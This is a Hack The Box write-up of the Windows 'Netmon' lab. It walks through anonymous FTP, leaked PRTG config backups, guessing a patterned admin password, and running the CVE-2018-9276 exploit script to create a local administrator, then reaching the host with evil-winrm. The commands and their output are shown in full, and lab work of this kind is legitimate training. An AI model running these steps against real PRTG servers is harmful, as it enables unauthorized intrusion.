---
title: "Netmon - Writeup"
linkTitle: "Netmon"
weight: 19
featured: true
platform: "HTB"
name: "Netmon"
os: "Windows"
difficulty: "Easy"
points: 20
release: "02 Mar 2019"
ip: "10.129.230.176"
# Drop a real avatar at static/img/htb/netmon.png and uncomment:
# avatar: "/img/htb/netmon.png"
tags: ["windows", "prtg", "anonymous-ftp", "config-file-leak", "password-pattern", "cve-2018-9276", "rce", "winrm", "evil-winrm", "administrator-shell"]
description: "Easy Windows box running PRTG Network Monitor. Anonymous FTP exposes the application's own configuration backups, leaking an encrypted admin password whose plaintext follows a predictable yearly pattern, then CVE-2018-9276 turns that authenticated session into a new local administrator over WinRM."
---

{{< htb name="Netmon" os="Windows" difficulty="Easy" points="20" release="02 Mar 2019" ip="10.129.230.176" platform="HTB" >}}

## Reconnaissance

```
(root㉿kali)# rustscan -a 10.129.230.176 -- -sCV
```
```
Open 10.129.230.176:21
Open 10.129.230.176:80
Open 10.129.230.176:135
Open 10.129.230.176:139
Open 10.129.230.176:445
Open 10.129.230.176:5985
Open 10.129.230.176:47001

PORT      STATE SERVICE      VERSION
21/tcp    open  ftp          Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
80/tcp    open  http         Indy httpd 18.1.37.13946 (Paessler PRTG bandwidth monitor)
445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

FTP allows anonymous login, port 80 is a **PRTG Network Monitor** instance, and 5985 confirms WinRM is reachable, a likely landing spot if credentials turn up.

## Enumeration

Browsing to port 80 drops straight into the PRTG login page.

![PRTG Network Monitor login page with prtgadmin pre-filled](/img/htb/netmon/01-prtg-login-prtgadmin.png)

```
Tried prtgadmin:prtgadmin (default credentials for PRTG), not successful
```

Default creds fail, but `nmap`'s `ftp-anon` result already flagged a route worth checking before attacking the web app directly.

```
(root㉿kali)# searchsploit PRTG
```
```
PRTG Network Monitor 18.2.38 - (Authenticated) Remote Code  | windows/webapps/46527.sh
```

There's a known authenticated RCE for this exact version line, so the real question becomes where to find valid credentials.

```
(root㉿kali)# ftp 10.129.230.176
```
```
Name (10.129.230.176:root): anonymous
230 User logged in.
ftp> ls
02-25-19  10:56PM       <DIR>          Program Files
```

Anonymous FTP lands on the filesystem root itself. PRTG stores its entire configuration, credentials included, in a known file, so that's the next target.

![Google result confirming PRTG's configuration file path under C:\ProgramData\Paessler\PRTG Network Monitor](/img/htb/netmon/02-prtg-config-path-search.png)

```
ftp> cd C:\ProgramData\Paessler\PRTG Network Monitor
ftp> ls
```
```
PRTG Configuration.dat
PRTG Configuration.old
PRTG Configuration.old.bak
```

Three generations of the config file are sitting here unprotected, including an older `.bak` copy that may not have been re-encrypted as carefully as the live one.

```
ftp> get "PRTG Configuration.dat"
ftp> get "PRTG Configuration.old"
ftp> get "PRTG Configuration.old.bak"
```

Searching the `.bak` file for "pass" turns up a plaintext credential comment left in the config.

![Search for "pass" inside PRTG Configuration.old.bak revealing dbpassword PrTg@dmin2018](/img/htb/netmon/03-config-bak-password-found.png)

## Initial Foothold

```
Tried to login with the credentials (prtgadmin:PrTg@dmin2018), failed
```

![Failed login attempt with the 2018 password](/img/htb/netmon/04-login-failed-2018.png)

The password is wrong but the pattern is obvious, `PrTg@dmin<year>`, matching the config's own date rather than its content. Bumping the year to the box's actual timeframe succeeds.

```
Tried PrTg@dmin2019, successful
```

![PRTG dashboard after logging in as prtgadmin](/img/htb/netmon/05-prtg-dashboard-success.png)

With an authenticated session, the known CVE-2018-9276 exploit can run. It needs a valid session cookie from the browser first.

![Browser DevTools Storage tab showing the PRTG session cookies](/img/htb/netmon/06-devtools-session-cookies.png)

```
(root㉿kali)# bash /root/46527.sh -u http://10.129.230.176 -c "_ga=GA1.4.631990958.1792085324; _gid=GA1.4.2112531380.1792085324; OCTOPUS1813713946=ezM2N0VEOEJDLTgyQzYtNEZBRi05NDc1LTBBQUUwMzIzQ0M4M30%3D;"
```
```
[*] Authenticated PRTG network Monitor remote code execution
[*] CVE: CVE-2018-9276

 [*] adding a new user 'pentest' with password 'P3nT3st!'
 [*] adding a user pentest to the administrators group
 [*] exploit completed new user 'pentest' with password 'P3nT3st!' created have fun!
```

PRTG's notification system lets an authenticated admin define a custom "Execute Program" or similar notification that runs arbitrary OS commands; CVE-2018-9276 abuses exactly that to create a brand-new local administrator, `pentest:P3nT3st!`, without touching the existing account at all.

```
(root㉿kali)# nxc winrm 10.129.230.176 -u 'pentest' -p 'P3nT3st!'
```
```
WINRM 10.129.230.176 5985 NETMON [+] netmon\pentest:P3nT3st! (Pwn3d!)
```

```
(root㉿kali)# evil-winrm -i 10.129.230.176 -u 'pentest' -p 'P3nT3st!'
```
```
*Evil-WinRM* PS C:\Users\pentest\Documents> type ../../Administrator/Desktop/root.txt
ef8ed12ccf481d5af0bf2d5cd7b11a6c
```

## Privilege Escalation

None needed. The CVE-2018-9276 exploit adds `pentest` directly to the local Administrators group, so the WinRM session already has full read access to both flags.

```
*Evil-WinRM* PS C:\Users\Public\Desktop> type ../../Public/Desktop/user.txt
1306a64858fa4d9d3a4a35f5ce05ca34
```

## Lessons learned

- Anonymous FTP access isn't just a listing to skim, it's worth treating as full read access to the filesystem and checking for any application's own config directory, especially one as well-known as PRTG's `C:\ProgramData\Paessler\PRTG Network Monitor`.
- A monitoring tool that stores its own credentials in a config file is a common pattern; multiple backup generations (`.dat`, `.old`, `.old.bak`) are worth pulling, older copies sometimes carry weaker protection or leftover plaintext.
- A failed password is sometimes still most of the answer. The leaked `PrTg@dmin2018` didn't work as-is, but recognizing it as a dated pattern and testing adjacent years cracked it in one guess.
- Once authenticated to an app with a public CVE, check the exploit's actual behavior before running it. This PRTG RCE creates a brand-new admin account rather than touching the existing one, so the resulting access is additive and doesn't risk breaking the original login.
